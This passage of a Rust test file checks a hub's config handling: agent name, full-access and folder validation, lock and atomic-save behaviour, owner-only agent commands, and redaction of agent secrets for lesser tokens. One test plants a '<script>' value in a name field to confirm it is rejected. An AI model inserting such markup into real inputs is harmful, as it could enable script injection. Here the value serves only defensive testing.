        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["name"], "Juno");
    // A bad name another writer left in the file reads as the default.
    std::fs::write(&path, "agents:\n  lookout:\n    name: \"<script>\"\n").unwrap();
    assert_eq!(
        Config::open(path).get()["agents"]["lookout"]["name"],
        "Juno"
    );
}

#[test]
fn running_summaries_default_on_and_round_trip_off() {
    assert_eq!(defaults()["agents"]["lookout"]["summaries"], true);
    assert!(lookout_summaries(&defaults()));
    assert!(lookout_summaries(&json!({})));
    assert!(!lookout_summaries(
        &json!({"agents":{"lookout":{"summaries":false}}})
    ));

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    assert_eq!(config.get()["agents"]["lookout"]["summaries"], true);
    let saved = config
        .save(
            json!({"ui":{"fontSize":15},"agents":{"lookout":{"summaries":false}}}),
            false,
        )
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["summaries"], false);
    // Saved off, read back off, and the name beside it is untouched.
    let reread = Config::open(path.clone()).get();
    assert_eq!(reread["agents"]["lookout"]["summaries"], false);
    assert_eq!(reread["agents"]["lookout"]["name"], "Juno");
    assert!(!lookout_summaries(&reread));
    // Anything but a boolean or null is refused on save, like the sibling
    // keys, and nothing else in the patch is applied.
    for bad in [json!("no"), json!(0), json!({"on": false})] {
        let refused = config
            .save(
                json!({"agents":{"lookout":{"summaries":bad},"worktreeRoot":"/x"}}),
                false,
            )
            .unwrap_err()
            .to_string();
        assert!(refused.contains("agents.lookout.summaries"), "{refused}");
    }
    assert_eq!(config.get()["agents"]["lookout"]["summaries"], false);
    assert_eq!(config.get()["agents"]["worktreeRoot"], "");
    // An explicit null resets it to the default.
    let saved = config
        .save(json!({"agents":{"lookout":{"summaries":null}}}), false)
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["summaries"], true);
    // A bad value another writer left in the file reads as the default.
    std::fs::write(&path, "agents:\n  lookout:\n    summaries: \"off\"\n").unwrap();
    let loaded = Config::open(path).get();
    assert_eq!(loaded["agents"]["lookout"]["summaries"], true);
    assert!(lookout_summaries(&loaded));
}

#[test]
fn the_assistants_full_access_defaults_on_and_round_trips_off() {
    use workspacer_hub::services::shell::config::lookout_full_access;
    assert_eq!(defaults()["agents"]["lookout"]["fullAccess"], true);
    assert!(lookout_full_access(&json!({})));

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    assert!(lookout_full_access(&config.get()));
    let set = |value: serde_json::Value| {
        // The font size keeps the file from being bare defaults, which a save refuses.
        config.save(
            json!({"ui":{"fontSize":15},"agents":{"lookout":{"fullAccess":value}}}),
            false,
        )
    };
    set(json!(false)).unwrap();
    assert!(!lookout_full_access(&Config::open(path.clone()).get()));
    let refused = set(json!("yes")).unwrap_err().to_string();
    assert!(refused.contains("agents.lookout.fullAccess"), "{refused}");
    assert!(!lookout_full_access(&config.get()));
    set(json!(null)).unwrap();
    assert!(lookout_full_access(&config.get()));
    // A mistyped value in the file never grants access.
    std::fs::write(&path, "agents:\n  lookout:\n    fullAccess: \"off\"\n").unwrap();
    assert!(!lookout_full_access(&Config::open(path).get()));
}

#[test]
fn the_assistants_folder_and_idle_reset_are_validated() {
    assert_eq!(defaults()["agents"]["lookout"]["cwd"], "");
    assert_eq!(defaults()["agents"]["lookout"]["freshAfterIdleHours"], 8);
    assert_eq!(lookout_cwd(&defaults()), None);
    assert_eq!(lookout_fresh_after_idle_hours(&defaults()), 8);
    assert_eq!(lookout_fresh_after_idle_hours(&json!({})), 8);

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    // An absolute folder on this platform: `/srv/juno` has no drive on Windows.
    let juno = if cfg!(windows) {
        r"C:\srv\juno"
    } else {
        "/srv/juno"
    };
    let saved = config
        .save(
            json!({"agents":{"lookout":{"cwd":format!("  {juno}  "),"freshAfterIdleHours":24}}}),
            false,
        )
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["cwd"], juno);
    assert_eq!(saved["agents"]["lookout"]["freshAfterIdleHours"], 24);
    assert_eq!(lookout_cwd(&saved).as_deref(), Some(juno));
    assert_eq!(lookout_fresh_after_idle_hours(&saved), 24);
    // Off is a value of its own, and `~` paths are kept as typed.
    let saved = config
        .save(
            json!({"agents":{"lookout":{"cwd":"~/assistant","freshAfterIdleHours":0}}}),
            false,
        )
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["cwd"], "~/assistant");
    assert_eq!(lookout_fresh_after_idle_hours(&saved), 0);
    // A relative folder, a control character, any other idle time or type
    // is refused on save, and nothing else in the patch is applied.
    for bad in [
        json!({"cwd":"relative/dir"}),
        json!({"cwd":"~"}),
        json!({"cwd":"~/"}),
        json!({"cwd":"/"}),
        json!({"cwd":"/a\nb"}),
        json!({"cwd":42}),
        json!({"freshAfterIdleHours":5}),
        json!({"freshAfterIdleHours":"8"}),
        json!({"freshAfterIdleHours":-1}),
        json!({"freshAfterIdleHours":true}),
    ] {
        let refused = config
            .save(
                json!({"agents":{"lookout":bad.clone(),"worktreeRoot":"/x"}}),
                false,
            )
            .unwrap_err()
            .to_string();
        assert!(refused.contains("agents.lookout."), "{bad}: {refused}");
    }
    assert_eq!(config.get()["agents"]["worktreeRoot"], "");
    assert_eq!(config.get()["agents"]["lookout"]["cwd"], "~/assistant");
    // Null resets each to its default. (Another key changes too: the hub
    // never replaces a populated file with bare defaults.)
    let saved = config
        .save(
            json!({"agents":{"lookout":{"cwd":null,"freshAfterIdleHours":null,"name":"Iris"}}}),
            false,
        )
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["cwd"], "");
    assert_eq!(saved["agents"]["lookout"]["freshAfterIdleHours"], 8);
    // Bad values another writer left in the file read as the defaults.
    std::fs::write(
        &path,
        "agents:\n  lookout:\n    cwd: rel\n    freshAfterIdleHours: 3\n",
    )
    .unwrap();
    let loaded = Config::open(path).get();
    assert_eq!(loaded["agents"]["lookout"]["cwd"], "");
    assert_eq!(loaded["agents"]["lookout"]["freshAfterIdleHours"], 8);
}

#[test]
fn invalid_selection_resets_only_its_pair_and_read_cache_tracks_external_lengths() {
    for invalid in ["null", "42"] {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.yaml");
        std::fs::write(
            &path,
            format!("customTop: keep\nui:\n  theme: light\nclaude:\n  defaultModel: {invalid}\n"),
        )
        .unwrap();
        let config = Config::open(path.clone());
        let value = config.get();
        assert_eq!(
            value["claude"]["defaultModel"],
            defaults()["claude"]["defaultModel"]
        );
        assert_eq!(
            value["claude"]["contextWindow"],
            defaults()["claude"]["contextWindow"]
        );
        assert_eq!(value["customTop"], "keep");
        assert_eq!(value["ui"]["theme"], "light");
        assert_eq!(std::fs::read_dir(dir.path()).unwrap().count(), 1);
        config.save(json!({"ui":{"fontSize":16}}), false).unwrap();
        assert_eq!(Config::open(path.clone()).get()["ui"]["fontSize"], 16);
        let stamp = std::fs::metadata(&path).unwrap().modified().unwrap();
        std::fs::write(&path, "ui:\n  theme: external\n").unwrap();
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_times(std::fs::FileTimes::new().set_modified(stamp))
            .unwrap();
        assert_eq!(config.get()["ui"]["theme"], "external");
        assert!(config.get()["terminal"].is_object());
    }
}

#[test]
fn save_merges_external_bytes_even_with_identical_timestamp_and_length() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    std::fs::write(&path, "ui:\n  theme: old-one\n").unwrap();
    let config = Config::open(path.clone());
    assert_eq!(config.get()["ui"]["theme"], "old-one");
    let original = std::fs::metadata(&path).unwrap();
    std::fs::write(&path, "ui:\n  theme: new-one\n").unwrap();
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_times(std::fs::FileTimes::new().set_modified(original.modified().unwrap()))
        .unwrap();
    let replaced = std::fs::metadata(&path).unwrap();
    assert_eq!(original.len(), replaced.len());
    assert_eq!(original.modified().unwrap(), replaced.modified().unwrap());
    let saved = config.save(json!({"ui":{"fontSize":19}}), false).unwrap();
    assert_eq!(saved["ui"]["theme"], "new-one");
    assert_eq!(Config::open(path).get()["ui"]["fontSize"], 19);
}

#[test]
fn lock_timeout_keeps_prior_value_and_recovers_after_release_or_stale_holder() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let lock = dir.path().join("config.yaml.lock");
    let config = Config::open(path.clone());
    config
        .save(json!({"ui":{"theme":"before"}}), false)
        .unwrap();
    let before = std::fs::read(&path).unwrap();
    std::fs::write(&lock, "other writer\n").unwrap();
    let started = std::time::Instant::now();
    let denied = config.save(json!({"ui":{"theme":"after"}}), false).unwrap();
    assert!(started.elapsed() < std::time::Duration::from_secs(5));
    assert_eq!(denied["ui"]["theme"], "before");
    assert_eq!(std::fs::read(&path).unwrap(), before);
    assert!(lock.exists(), "a live competing lock must be left alone");
    std::fs::remove_file(&lock).unwrap();
    assert_eq!(
        config.save(json!({"ui":{"theme":"after"}}), false).unwrap()["ui"]["theme"],
        "after"
    );
    assert!(!lock.exists());
    let contract: serde_json::Value =
        serde_json::from_str(include_str!("../../../contracts/config-lock.json")).unwrap();
    assert_eq!(contract["lockFileSuffix"], ".lock");
    let stale_ms = contract["staleMs"].as_u64().unwrap();
    std::fs::write(&lock, "crashed writer\n").unwrap();
    std::fs::OpenOptions::new()
        .write(true)
        .open(&lock)
        .unwrap()
        .set_times(std::fs::FileTimes::new().set_modified(
            std::time::SystemTime::now() - std::time::Duration::from_millis(stale_ms + 1000),
        ))
        .unwrap();
    assert_eq!(
        config
            .save(json!({"ui":{"theme":"recovered"}}), false)
            .unwrap()["ui"]["theme"],
        "recovered"
    );
    assert!(!lock.exists());
}

#[cfg(unix)]
#[test]
fn atomic_config_save_keeps_existing_readers_on_complete_prior_bytes() {
    use std::io::Read;
    use std::os::unix::fs::MetadataExt;
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    config
        .save(json!({"ui":{"theme":"before"}}), false)
        .unwrap();
    let before = std::fs::read(&path).unwrap();
    let mut reader = std::fs::File::open(&path).unwrap();
    let old_inode = reader.metadata().unwrap().ino();
    config.save(json!({"ui":{"theme":"after"}}), false).unwrap();
    assert_ne!(std::fs::metadata(&path).unwrap().ino(), old_inode);
    let mut still_readable = Vec::new();
    reader.read_to_end(&mut still_readable).unwrap();
    assert_eq!(still_readable, before);
    assert_eq!(Config::open(path).get()["ui"]["theme"], "after");
}

#[test]
fn how_long_chats_are_kept_is_checked_when_saved_and_no_other_save_touches_it() {
    assert!(defaults().get("chats").is_none());
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    let kept = json!({"keepDays": 30, "toolOutputDays": 0, "backupFolder": ""});
    config.save(json!({"chats": kept}), true).unwrap();
    for bad in [
        json!(30),
        json!({"keepDays": -1}),
        json!({"keepDays": "30"}),
        json!({"toolOutputDays": 40_000}),
        json!({"backupFolder": "backups"}),
    ] {
        let error = config
            .save(json!({"chats": bad.clone(), "ui": {"theme": "dark"}}), true)
            .expect_err(&bad.to_string());
        assert!(error.to_string().contains("chats"), "{error}");
    }
    // Neither somebody else's save nor one of another setting changes it, and
    // what this version does not know stays.
    config
        .save(json!({"chats": {"later": "kept"}}), true)
        .unwrap();
    config
        .save(
            json!({"chats": {"keepDays": 1}, "ui": {"fontSize": 20}}),
            false,
        )
        .unwrap();
    let stored = Config::open(path.clone()).read().unwrap();
    assert_eq!(stored["ui"]["fontSize"], 20);
    assert_eq!(
        stored["chats"],
        json!({"keepDays": 30, "toolOutputDays": 0, "backupFolder": "", "later": "kept"})
    );
    // A value somebody typed wrong stays as typed, and stops no other save.
    std::fs::write(&path, "chats:\n  keepDays: soon\n").unwrap();
    config.save(json!({"ui": {"theme": "dark"}}), true).unwrap();
    assert_eq!(config.read().unwrap()["chats"]["keepDays"], "soon");
    config
        .save(json!({"chats": {"keepDays": 7}}), true)
        .unwrap();
    assert_eq!(config.read().unwrap()["chats"]["keepDays"], 7);
}

/// `get` answers with defaults then, which nobody chose.
#[test]
fn a_config_that_cannot_be_read_says_so() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    std::fs::write(&path, "chats:\n  toolOutputDays: 0\n").unwrap();
    let config = Config::open(path.clone());
    assert_eq!(config.read().unwrap()["chats"]["toolOutputDays"], 0);
    for broken in ["", "ui: [broken\n", "[one, two]\n"] {
        std::fs::write(&path, broken).unwrap();
        config.read().expect_err(broken);
        // Also after a save, which then only holds in memory.
        config.save(json!({"ui": {"theme": "dark"}}), true).unwrap();
        config.read().expect_err(broken);
    }
    std::fs::remove_file(&path).unwrap();
    config.read().expect_err("gone");
    std::fs::write(&path, "chats:\n  toolOutputDays: 5\n").unwrap();
    assert_eq!(config.read().unwrap()["chats"]["toolOutputDays"], 5);
}

#[test]
fn acp_agents_default_empty_and_only_the_owner_can_write_them() {
    assert_eq!(defaults()["acp"], json!({"agents": []}));
    let current = defaults();
    let agents = json!({"agents": [
        {"id": "gem", "name": "Gemini", "command": "gemini", "args": ["--acp"]},
        {"id": "rel", "name": "Relative", "command": "./agent"}
    ]});
    // A bus caller cannot add an agent (a command the host would run).
    let bus = merge_patch(&current, json!({"acp": agents.clone()}), false).unwrap();
    assert_eq!(bus["acp"], json!({"agents": []}));
    // The owner can; a relative command is stored, and refused at launch.
    let owner = merge_patch(&current, json!({"acp": agents.clone()}), true).unwrap();
    assert_eq!(owner["acp"], agents);
    let error = workspacer_hub::services::launch::acp_agents::configured_agent(&owner, "rel")
        .unwrap_err()
        .to_string();
    assert!(error.contains("relative"), "{error}");
}

#[test]
fn acp_agent_env_values_are_the_owners_alone_and_survive_a_redacted_save() {
    use workspacer_hub::services::shell::config::{REDACTED_VALUE, redact_host_secrets};
    let stored = deep_merge(
        &defaults(),
        &json!({"acp": {"agents": [
            {"id": "gem", "command": "gemini", "env": {"API_KEY": "secret", "MODE": "fast"}},
            {"id": "bare", "command": "bare-agent"}
        ]}}),
    );
    // The owner reads every value; anyone else reads the keys only.
    assert_eq!(redact_host_secrets(stored.clone(), true), stored);
    let seen = redact_host_secrets(stored.clone(), false);
    assert_eq!(
        seen["acp"]["agents"][0]["env"],
        json!({"API_KEY": REDACTED_VALUE, "MODE": REDACTED_VALUE})
    );
    assert_eq!(seen["acp"]["agents"][0]["command"], "gemini");
    assert!(seen["acp"]["agents"][1].get("env").is_none());

    // The owner saves what it was shown with one value changed: the
    // placeholder keeps the stored secret, the new value applies, and a
    // placeholder with nothing behind it is dropped.
    let mut agents = seen["acp"].clone();
    agents["agents"][0]["env"]["MODE"] = json!("slow");
    agents["agents"][0]["env"]["NEW"] = json!(REDACTED_VALUE);
    let saved = merge_patch(&stored, json!({ "acp": agents }), true).unwrap();
    assert_eq!(
        saved["acp"]["agents"][0]["env"],
        json!({"API_KEY": "secret", "MODE": "slow"})
    );
    // An agent renamed to another id does not inherit the old one's values.
    let renamed = merge_patch(
        &stored,
        json!({"acp": {"agents": [{"id": "other", "command": "gemini", "env": {"API_KEY": REDACTED_VALUE}}]}}),
        true,
    )
    .unwrap();
    assert_eq!(renamed["acp"]["agents"][0]["env"], json!({}));
}

#[tokio::test]
async fn a_view_caller_reads_acp_agent_env_keys_but_not_their_values() {
    use workspacer_hub::{Hub, Options, Status, auth, client::Client};
    let dir = tempfile::tempdir().unwrap();
    let tokens = dir.path().join("tokens.json");
    let viewer = auth::mint(&tokens, auth::Scope::View, "phone").unwrap();
    let operator = auth::mint(&tokens, auth::Scope::Operator, "laptop").unwrap();
    let mut options = Options::default();
    options.token = "owner".into();
    options.scoped_tokens = Some(tokens);
    options.listen = Some("127.0.0.1:0".parse().unwrap());
    options.config_dir = Some(dir.path().join("config"));
    options.data_dir = Some(dir.path().join("data"));
    let hub = Hub::start(options).unwrap();
    hub.ready().await.unwrap();
    let address = match hub.handle().status().borrow().clone() {
        Status::Ready {
            address: Some(address),
            ..
        } => address,
        _ => panic!("listener absent"),
    };
    let owner = Client::connect(&hub.handle()).await.unwrap();
    let env = json!({"API_KEY": "secret"});
    let saved = owner
        .call(
            "config.save",
            json!({"acp": {"agents": [{"id": "gem", "command": "gemini", "env": env}]}}),
        )
        .await
        .unwrap();
    assert_eq!(
        saved["acp"]["agents"][0]["env"], env,
        "the owner reads it back"
    );
    assert_eq!(
        owner.call("config.get", json!({})).await.unwrap()["acp"]["agents"][0]["env"],
        env
    );

    let redacted = json!({"API_KEY": "<redacted>"});
    let view = Client::connect_remote(&format!("ws://{address}/bus"), &viewer.token)
        .await
        .unwrap();
    let read = view.call("config.get", json!({})).await.unwrap();
    assert_eq!(read["acp"]["agents"][0]["env"], redacted);
    // An operator token is not the owner either: what it reads, reloads or
    // gets back from a save hides the values, and its save keeps them.
    let operator = Client::connect_remote(&format!("ws://{address}/bus"), &operator.token)
        .await
        .unwrap();
    for (method, params) in [
        ("config.get", json!({})),
        ("config.reload", json!({})),
        (
            "config.save",
            json!({"ui": {"theme": "after"}, "acp": read["acp"].clone()}),
        ),
    ] {
        let read = operator.call(method, params).await.unwrap();
        assert_eq!(read["acp"]["agents"][0]["env"], redacted, "{method}");
    }
    assert_eq!(
        owner.call("config.get", json!({})).await.unwrap()["acp"]["agents"][0]["env"],
        env,
        "the stored value is untouched"
    );
    hub.shutdown().unwrap();
}

/// `sessions: []` would drop the owner's `sessions.idleShutdownMinutes` with
/// the section it replaces.
#[test]
fn only_the_owner_replaces_a_section_that_holds_a_host_trusted_key() {
    let current = json!({"sessions": {"idleShutdownMinutes": 0}, "agents": {"binaries": {}}});
    for value in [json!([]), json!("x"), json!(false)] {
        for section in ["sessions", "agents"] {
            let kept = merge_patch(&current, json!({section: value}), false).unwrap();
            assert_eq!(kept, merge_patch(&current, json!({}), false).unwrap());
        }
    }
    let kept = merge_patch(
        &current,
        json!({"sessions": {"idleShutdownMinutes": 9, "promptSuggestions": true}}),
        false,
    )
    .unwrap();
    assert_eq!(
        kept["sessions"],
        json!({"idleShutdownMinutes": 0, "promptSuggestions": true})
    );
}
